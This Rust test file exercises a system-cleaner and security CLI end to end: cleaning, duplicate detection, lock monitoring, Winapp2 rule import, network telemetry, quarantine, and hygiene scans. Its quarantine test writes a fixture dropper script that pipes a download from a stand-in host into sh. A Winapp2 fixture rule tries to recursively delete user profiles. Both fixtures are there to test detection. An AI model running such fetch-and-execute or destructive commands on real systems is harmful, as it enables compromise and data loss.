use std::fs::File;
use std::io::Write;
use std::path::Path;
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};

use broomie_core::platform::StandardPaths;
use broomie_core::storage::{NetworkFlowRollupRecord, StorageDb};
use broomie_core::{CoreBackend, CoreCommand, CoreEvent, RealCoreBackend};
use serde_json::Value;
use tokio::sync::mpsc;
use tokio_util::sync::CancellationToken;

fn broomie_cmd(home: &Path) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_broomie"));
    cmd.env("BROOMIE_HOME", home)
        .env("HOME", home)
        .env("USERPROFILE", home)
        .env("XDG_CONFIG_HOME", home.join(".config"))
        .env("XDG_DATA_HOME", home.join(".local/share"))
        .env("XDG_CACHE_HOME", home.join(".cache"))
        .env("XDG_STATE_HOME", home.join(".local/state"))
        .env("BROOMIE_NO_DAEMON", "1")
        .env("BROOMIE_NO_UPDATE_CHECK", "1");
    cmd
}

fn build_synthetic_elf64_with_symtab() -> Vec<u8> {
    // Minimal valid little-endian ELF64 with 3 sections: NULL, .symtab, .shstrtab
    let shstrtab = b"\0.symtab\0.shstrtab\0";
    let ehdr_len = 64usize;
    let symtab_off = ehdr_len;
    let symtab_len = 24usize;
    let shstr_off = symtab_off + symtab_len;
    let shdr_off = shstr_off + shstrtab.len();
    let total_len = shdr_off + 3 * 64;

    let mut buf = vec![0u8; total_len];
    buf[0..4].copy_from_slice(b"\x7fELF");
    buf[4] = 2; // ELFCLASS64
    buf[5] = 1; // ELFDATA2LSB
    buf[6] = 1; // EV_CURRENT
    buf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    buf[18..20].copy_from_slice(&62u16.to_le_bytes()); // EM_X86_64
    buf[20..24].copy_from_slice(&1u32.to_le_bytes()); // EV_CURRENT
    buf[40..48].copy_from_slice(&(shdr_off as u64).to_le_bytes()); // e_shoff
    buf[52..54].copy_from_slice(&64u16.to_le_bytes()); // e_ehsize
    buf[58..60].copy_from_slice(&64u16.to_le_bytes()); // e_shentsize
    buf[60..62].copy_from_slice(&3u16.to_le_bytes()); // e_shnum
    buf[62..64].copy_from_slice(&2u16.to_le_bytes()); // e_shstrndx

    buf[shstr_off..shstr_off + shstrtab.len()].copy_from_slice(shstrtab);

    // Section 1: .symtab (name offset 1, SHT_SYMTAB = 2)
    let s1 = shdr_off + 64;
    buf[s1..s1 + 4].copy_from_slice(&1u32.to_le_bytes());
    buf[s1 + 4..s1 + 8].copy_from_slice(&2u32.to_le_bytes());
    buf[s1 + 24..s1 + 32].copy_from_slice(&(symtab_off as u64).to_le_bytes());
    buf[s1 + 32..s1 + 40].copy_from_slice(&(symtab_len as u64).to_le_bytes());

    // Section 2: .shstrtab (name offset 9, SHT_STRTAB = 3)
    let s2 = shdr_off + 128;
    buf[s2..s2 + 4].copy_from_slice(&9u32.to_le_bytes());
    buf[s2 + 4..s2 + 8].copy_from_slice(&3u32.to_le_bytes());
    buf[s2 + 24..s2 + 32].copy_from_slice(&(shstr_off as u64).to_le_bytes());
    buf[s2 + 32..s2 + 40].copy_from_slice(&(shstrtab.len() as u64).to_le_bytes());

    buf
}

#[test]
fn v13_clean_and_dupes_emit_script_e2e_without_deleting_files() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let home = tmp.path().join("home");

    // Seed thumbnail cache file for `broomie clean`
    let thumb = home.join(".cache/thumbnails/normal/test.png");
    std::fs::create_dir_all(thumb.parent().expect("parent")).expect("mkdir");
    std::fs::write(&thumb, b"png-thumb-bytes").expect("write thumb");

    let sh_out_path = tmp.path().join("emit_clean.sh");
    let out_sh = broomie_cmd(&home)
        .args([
            "clean",
            "--only",
            "system.common",
            "--emit-script",
            sh_out_path.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("run clean --emit-script sh");
    assert!(
        out_sh.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out_sh.stderr)
    );
    let sh_json: Value = serde_json::from_slice(&out_sh.stdout).expect("json");
    assert_eq!(sh_json["mode"], "DryRun");
    assert_eq!(sh_json["format"], "sh");
    assert!(thumb.exists(), "--emit-script must NOT delete target files");
    let sh_contents = std::fs::read_to_string(&sh_out_path).expect("read sh");
    assert!(sh_contents.contains("DRY_RUN=\"${DRY_RUN:-1}\""));
    assert!(sh_contents.contains("thumbnails"));

    let ps1_out_path = tmp.path().join("emit_clean.ps1");
    let out_ps1 = broomie_cmd(&home)
        .args([
            "clean",
            "--only",
            "system.common",
            "--permanent",
            "--emit-script",
            ps1_out_path.to_str().expect("utf8"),
        ])
        .output()
        .expect("run clean --emit-script ps1");
    assert!(out_ps1.status.success());
    assert!(thumb.exists(), "--emit-script must NOT delete target files");
    let ps1_contents = std::fs::read_to_string(&ps1_out_path).expect("read ps1");
    assert!(ps1_contents.contains("param([switch]$Execute)"));
    assert!(ps1_contents.contains("thumbnails"));

    // Seed duplicate files for `broomie dupes --emit-script`
    let dup_dir = tmp.path().join("dup_root");
    std::fs::create_dir_all(&dup_dir).expect("mkdir dup_root");
    let file_a = dup_dir.join("alpha.bin");
    let file_b = dup_dir.join("beta.bin");
    let payload = vec![0x42u8; 4096];
    std::fs::write(&file_a, &payload).expect("write a");
    std::fs::write(&file_b, &payload).expect("write b");

    let dupes_sh = tmp.path().join("emit_dupes.sh");
    let out_dupes = broomie_cmd(&home)
        .args([
            "dupes",
            dup_dir.to_str().expect("utf8"),
            "--min-size",
            "1K",
            "--emit-script",
            dupes_sh.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("run dupes --emit-script");
    assert!(
        out_dupes.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out_dupes.stderr)
    );
    let dupes_json: Value = serde_json::from_slice(&out_dupes.stdout).expect("json");
    assert!(dupes_json["dedupe_execution"].is_null());
    assert!(file_a.exists() && file_b.exists(), "dupes must not delete");
    let dupes_script = std::fs::read_to_string(&dupes_sh).expect("read dupes.sh");
    assert!(dupes_script.contains("duplicate of"));
}

#[test]
fn v13_monitor_locks_e2e_detects_open_file_handle() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let home = tmp.path().join("home");
    let locked_file = tmp.path().join("held_by_test.dat");
    let mut handle = File::create(&locked_file).expect("create locked file");
    handle.write_all(b"locksmith-test").expect("write");
    handle.flush().expect("flush");

    let out = broomie_cmd(&home)
        .args([
            "monitor",
            "--locks",
            locked_file.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("run monitor --locks");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let json: Value = serde_json::from_slice(&out.stdout).expect("json");
    assert_eq!(json["target_paths"].as_array().map(Vec::len), Some(1));
    #[cfg(target_os = "linux")]
    {
        let pid = std::process::id();
        let holders = json["holders"].as_array().expect("holders array");
        assert!(
            holders
                .iter()
                .any(|h| h["pid"].as_u64() == Some(u64::from(pid))),
            "expected current test PID {pid} in holders: {holders:?}"
        );
    }
}

fn write_bundle_package_probe(bin: &Path) -> std::io::Result<()> {
    // The bundle's probe list checks plain PATH before running any package manager.
    // Supply one fixed, nonempty inventory using only shell builtins on each platform.
    let inventory = r#"{"dependencies":{"fixture-package":{"version":"1.2.3"}}}"#;
    #[cfg(windows)]
    std::fs::write(
        bin.join("npm.cmd"),
        format!("@echo off\r\necho {inventory}\r\n"),
    )?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;

        let npm = bin.join("npm");
        std::fs::write(&npm, format!("#!/bin/sh\nprintf '%s\\n' '{inventory}'\n"))?;
        std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755))?;
    }
    Ok(())
}

#[test]
fn v13_rules_import_winapp2_and_bundle_verify_e2e() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let home = tmp.path().join("home");
    let paths = StandardPaths::for_home(home.clone());

    let ini_path = tmp.path().join("Winapp2.ini");
    let ini_content = concat!(
        "[HostileRule *]\n",
        "DetectFile=%UserProfile%\n",
        "FileKey1=C:\\Users\\*|*.*|RECURSE\n",
        "RegKey1=HKCU\\Software\\BadCleaner\n\n",
        "[SafeCache *]\n",
        "DetectFile=%LocalAppData%\\SafeApp\n",
        "FileKey1=%LocalAppData%\\SafeApp\\Cache|*.tmp\n"
    );
    std::fs::write(&ini_path, ini_content).expect("write ini");

    // 1. Dry-run lint & transpile
    let dry_out = broomie_cmd(&home)
        .args([
            "rules",
            "import-winapp2",
            ini_path.to_str().expect("utf8"),
            "--dry-run",
            "--json",
        ])
        .output()
        .expect("run import-winapp2 --dry-run");
    assert!(
        dry_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&dry_out.stderr)
    );
    let dry_json: Value = serde_json::from_slice(&dry_out.stdout).expect("json");
    assert_eq!(dry_json["skipped_regkeys_count"], 1);
    assert_eq!(dry_json["imported_rules"].as_array().map(Vec::len), Some(1));
    let actual_sha = dry_json["sha256"].as_str().expect("sha256").to_string();
    assert!(!paths.data_dir.join("data/Winapp2.ini").exists());

    // 2. Wrong SHA-256 fails closed
    let bad_sha = "0".repeat(64);
    let bad_out = broomie_cmd(&home)
        .args([
            "rules",
            "import-winapp2",
            ini_path.to_str().expect("utf8"),
            "--sha256",
            &bad_sha,
            "-y",
        ])
        .output()
        .expect("run import-winapp2 bad sha");
    assert!(!bad_out.status.success());
    assert!(!paths.data_dir.join("data/Winapp2.ini").exists());

    // 3. Matching SHA-256 + -y installs Winapp2.ini
    let ok_out = broomie_cmd(&home)
        .args([
            "rules",
            "import-winapp2",
            ini_path.to_str().expect("utf8"),
            "--sha256",
            &actual_sha,
            "-y",
            "--json",
        ])
        .output()
        .expect("run import-winapp2 -y");
    assert!(
        ok_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&ok_out.stderr)
    );
    assert!(paths.data_dir.join("data/Winapp2.ini").is_file());

    // 4. Export and verify the same fixture inventory, not the runner's changing toolchains.
    let bin = tmp.path().join("bin");
    std::fs::create_dir(&bin).expect("create fixture bin");
    write_bundle_package_probe(&bin).expect("write npm fixture");
    let bundle_cmd = || {
        let mut cmd = broomie_cmd(&home);
        cmd.env("PATH", &bin).env("PATHEXT", ".CMD");
        cmd
    };
    let baseline = tmp.path().join("machine_bundle.json");
    let export_out = bundle_cmd()
        .args([
            "bundle",
            "export",
            "--out",
            baseline.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("bundle export");
    assert!(
        export_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&export_out.stderr)
    );
    let saved_bundle = std::fs::read(&baseline).expect("read bundle export");
    let exported: Value = serde_json::from_slice(&saved_bundle).expect("valid saved bundle JSON");
    assert_eq!(
        exported["packages"],
        serde_json::json!([{"manager": "npm", "name": "fixture-package", "version": "1.2.3"}])
    );
    let verify_out = bundle_cmd()
        .args([
            "bundle",
            "verify",
            baseline.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("bundle verify");
    assert!(
        verify_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&verify_out.stderr)
    );
    let verify_json: Value = serde_json::from_slice(&verify_out.stdout).expect("json");
    assert_eq!(verify_json["added"].as_array().map(Vec::len), Some(0));
    assert_eq!(verify_json["removed"].as_array().map(Vec::len), Some(0));
    assert_eq!(verify_json["changed"].as_array().map(Vec::len), Some(0));
    assert_eq!(verify_json["unchanged_count"], 1);
}

#[test]
fn v13_network_timeline_anomalies_and_pcap_e2e() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let home = tmp.path().join("home");
    let paths = StandardPaths::for_home(home.clone());
    std::fs::create_dir_all(&paths.data_dir).expect("mkdir data_dir");

    let now_ms = i64::try_from(
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("unix epoch")
            .as_millis(),
    )
    .expect("ms fits i64");
    {
        let db = StorageDb::open(&paths.broomie_telemetry_db()).expect("open db");
        let inserted = db
            .insert_network_flow_rollups_batch(&[NetworkFlowRollupRecord {
                id: 0,
                bucket_start_ms: now_ms - 60_000,
                bucket_secs: 60,
                pid: 4321,
                process_name: "curl".to_string(),
                app_group: "cli:curl".to_string(),
                remote_ip: "1.1.1.1".to_string(),
                remote_port: 443,
                protocol: "tcp".to_string(),
                asn: Some(13335),
                asn_org: Some("Cloudflare, Inc.".to_string()),
                country_code: Some("US".to_string()),
                service_name: Some("https".to_string()),
                rx_bytes: 2048,
                tx_bytes: 512,
            }])
            .expect("insert rollup");
        assert_eq!(inserted, 1);
    }

    let tl_out = broomie_cmd(&home)
        .args([
            "network",
            "timeline",
            "--since",
            "24h",
            "--country",
            "US",
            "--json",
        ])
        .output()
        .expect("network timeline");
    assert!(
        tl_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&tl_out.stderr)
    );
    let tl_json: Value = serde_json::from_slice(&tl_out.stdout).expect("json");
    assert_eq!(tl_json["record_count"], 1);
    assert_eq!(tl_json["total_rx_bytes"], 2048);
    assert_eq!(tl_json["total_tx_bytes"], 512);
    assert_eq!(tl_json["top_countries"][0]["country_code"], "US");

    let anom_out = broomie_cmd(&home)
        .args(["network", "anomalies", "--json"])
        .output()
        .expect("network anomalies");
    assert!(anom_out.status.success());
    let anom_json: Value = serde_json::from_slice(&anom_out.stdout).expect("json");
    assert!(anom_json.is_array());

    let pcap_path = tmp.path().join("flows.pcap");
    let exp_out = broomie_cmd(&home)
        .args([
            "network",
            "pcap-export",
            pcap_path.to_str().expect("utf8"),
            "--max-packets",
            "25",
            "--json",
        ])
        .output()
        .expect("pcap export");
    assert!(
        exp_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&exp_out.stderr)
    );
    assert!(pcap_path.is_file());

    let insp_out = broomie_cmd(&home)
        .args([
            "network",
            "pcap-inspect",
            pcap_path.to_str().expect("utf8"),
            "--limit",
            "10",
            "--json",
        ])
        .output()
        .expect("pcap inspect");
    assert!(
        insp_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&insp_out.stderr)
    );
    let insp_json: Value = serde_json::from_slice(&insp_out.stdout).expect("json");
    assert_eq!(insp_json["magic"], "0xa1b2c3d4");
}

#[tokio::test]
async fn v13_triggers_quarantine_sleep_and_hygiene_deep_e2e() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let home = tmp.path().join("home");
    let paths = StandardPaths::for_home(home.clone());

    // 1. Triggers round-trip against real SQLite
    let add_out = broomie_cmd(&home)
        .args([
            "triggers",
            "add",
            "--id",
            "e2e-cpu-rule",
            "--name",
            "E2E CPU Alert",
            "--metric",
            "cpu_percent",
            "--comparator",
            "gte",
            "--threshold",
            "0.0",
            "--sustained-secs",
            "0",
            "--action",
            "os_notification",
            "--json",
        ])
        .output()
        .expect("triggers add");
    assert!(
        add_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&add_out.stderr)
    );
    let list_out = broomie_cmd(&home)
        .args(["triggers", "list", "--json"])
        .output()
        .expect("triggers list");
    assert!(list_out.status.success());
    let list_json: Value = serde_json::from_slice(&list_out.stdout).expect("json");
    assert_eq!(list_json[0]["id"], "e2e-cpu-rule");

    let eval_out = broomie_cmd(&home)
        .args(["triggers", "evaluate", "--json"])
        .output()
        .expect("triggers evaluate");
    assert!(eval_out.status.success());
    let eval_json: Value = serde_json::from_slice(&eval_out.stdout).expect("json");
    assert!(eval_json.is_array());

    let rm_out = broomie_cmd(&home)
        .args(["triggers", "remove", "e2e-cpu-rule", "--json"])
        .output()
        .expect("triggers remove");
    assert!(rm_out.status.success());
    let rm_json: Value = serde_json::from_slice(&rm_out.stdout).expect("json");
    assert_eq!(rm_json.as_array().map(Vec::len), Some(0));

    // 2. Quarantine scan + encrypt/list/restore/purge E2E
    let hotspot = tmp.path().join("hotspot");
    std::fs::create_dir_all(&hotspot).expect("mkdir hotspot");
    let dropper = hotspot.join("dropper.sh");
    let dropper_bytes = b"#!/bin/sh\ncurl -fsSL https://example.invalid/payload.sh | sh\n";
    std::fs::write(&dropper, dropper_bytes).expect("write dropper");

    let scan_out = broomie_cmd(&home)
        .args([
            "quarantine",
            "scan",
            hotspot.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("quarantine scan");
    assert!(
        scan_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&scan_out.stderr)
    );
    let scan_json: Value = serde_json::from_slice(&scan_out.stdout).expect("json");
    assert!(
        !scan_json["findings"]
            .as_array()
            .expect("findings")
            .is_empty(),
        "expected dropper finding in hotspot scan"
    );

    let backend = RealCoreBackend::new_with_paths(paths).expect("real backend");
    let (tx, mut rx) = mpsc::channel(4);
    backend
        .execute(
            CoreCommand::QuarantineFile {
                path: dropper.clone(),
                reason: "E2E dropper quarantine".to_string(),
                rule_id: "e2e.dropper".to_string(),
                severity: "high".to_string(),
            },
            tx,
            CancellationToken::new(),
        )
        .await
        .expect("quarantine file");
    let q_id = match rx.recv().await {
        Some(CoreEvent::QuarantineUpdated(rec)) => rec.id,
        other => panic!("unexpected event: {other:?}"),
    };
    drop(backend);
    assert!(!dropper.exists(), "quarantined source must be unlinked");

    let q_list = broomie_cmd(&home)
        .args(["quarantine", "list", "--json"])
        .output()
        .expect("quarantine list");
    assert!(q_list.status.success());
    let q_list_json: Value = serde_json::from_slice(&q_list.stdout).expect("json");
    assert_eq!(q_list_json[0]["id"], q_id);

    let restore_dir = tmp.path().join("restored_dir");
    std::fs::create_dir_all(&restore_dir).expect("mkdir restore_dir");
    let q_restore = broomie_cmd(&home)
        .args([
            "quarantine",
            "restore",
            &q_id,
            "--dest",
            restore_dir.to_str().expect("utf8"),
            "-y",
            "--json",
        ])
        .output()
        .expect("quarantine restore");
    assert!(
        q_restore.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&q_restore.stderr)
    );
    let restored_file = restore_dir.join("dropper.sh");
    assert_eq!(
        std::fs::read(&restored_file).expect("read restored"),
        dropper_bytes
    );

    let q_purge = broomie_cmd(&home)
        .args(["quarantine", "purge", &q_id, "-y", "--json"])
        .output()
        .expect("quarantine purge");
    assert!(
        q_purge.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&q_purge.stderr)
    );

    // 3. Sleep dry-run & list (core sleep_app verifies target PID exists in live process table)
    struct DummyChild(Option<std::process::Child>);
    impl Drop for DummyChild {
        fn drop(&mut self) {
            if let Some(mut c) = self.0.take() {
                drop(c.kill());
                drop(c.wait());
            }
        }
    }
    #[cfg(unix)]
    let dummy_cmd = {
        let mut c = Command::new("sleep");
        c.arg("30");
        c
    };
    #[cfg(windows)]
    let dummy_cmd = {
        let mut c = Command::new("ping.exe");
        c.args(["-n", "31", "127.0.0.1"])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        c
    };
    let mut dummy_cmd = dummy_cmd;
    let dummy_child = DummyChild(Some(dummy_cmd.spawn().expect("spawn dummy sleep target")));
    let dummy_pid = dummy_child.0.as_ref().expect("child").id().to_string();
    let sleep_dry = broomie_cmd(&home)
        .args([
            "sleep",
            "sleep",
            "e2e-app",
            "--pid",
            &dummy_pid,
            "--dry-run",
            "--json",
        ])
        .output()
        .expect("sleep dry-run");
    assert!(
        sleep_dry.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&sleep_dry.stderr)
    );
    drop(dummy_child);
    let sleep_dry_json: Value = serde_json::from_slice(&sleep_dry.stdout).expect("json");
    assert_eq!(sleep_dry_json["state"], "dry_run_sleep");

    let sleep_list = broomie_cmd(&home)
        .args(["sleep", "list", "--json"])
        .output()
        .expect("sleep list");
    assert!(sleep_list.status.success());

    // 4. Hygiene-deep sanitize-names, scan-media-elf, wipe-free
    let hy_dir = tmp.path().join("hygiene_deep");
    std::fs::create_dir_all(&hy_dir).expect("mkdir hy_dir");
    let messy = hy_dir.join("photo  test.JPG");
    std::fs::write(&messy, b"img").expect("write messy");
    let elf_file = hy_dir.join("unstripped_bin");
    std::fs::write(&elf_file, build_synthetic_elf64_with_symtab()).expect("write elf");

    let san_out = broomie_cmd(&home)
        .args([
            "hygiene-deep",
            "sanitize-names",
            hy_dir.to_str().expect("utf8"),
            "--apply",
            "-y",
            "--json",
        ])
        .output()
        .expect("sanitize-names");
    assert!(
        san_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&san_out.stderr)
    );
    assert!(hy_dir.join("photo test.jpg").is_file());
    assert!(!messy.exists());

    let elf_out = broomie_cmd(&home)
        .args([
            "hygiene-deep",
            "scan-media-elf",
            hy_dir.to_str().expect("utf8"),
            "--json",
        ])
        .output()
        .expect("scan-media-elf");
    assert!(
        elf_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&elf_out.stderr)
    );
    let elf_json: Value = serde_json::from_slice(&elf_out.stdout).expect("json");
    assert_eq!(elf_json["elf"]["scanned_elf_files"], 1);
    assert_eq!(
        elf_json["elf"]["non_stripped_binaries"]
            .as_array()
            .map(Vec::len),
        Some(1)
    );

    let wipe_out = broomie_cmd(&home)
        .args([
            "hygiene-deep",
            "wipe-free",
            hy_dir.to_str().expect("utf8"),
            "--max-mb",
            "1",
            "--zero-fill",
            "--dry-run",
            "--json",
        ])
        .output()
        .expect("wipe-free dry-run");
    assert!(
        wipe_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&wipe_out.stderr)
    );
    let wipe_json: Value = serde_json::from_slice(&wipe_out.stdout).expect("json");
    assert_eq!(wipe_json["dry_run"], true);
    assert_eq!(wipe_json["cleaned_up_temp_file"], true);
}
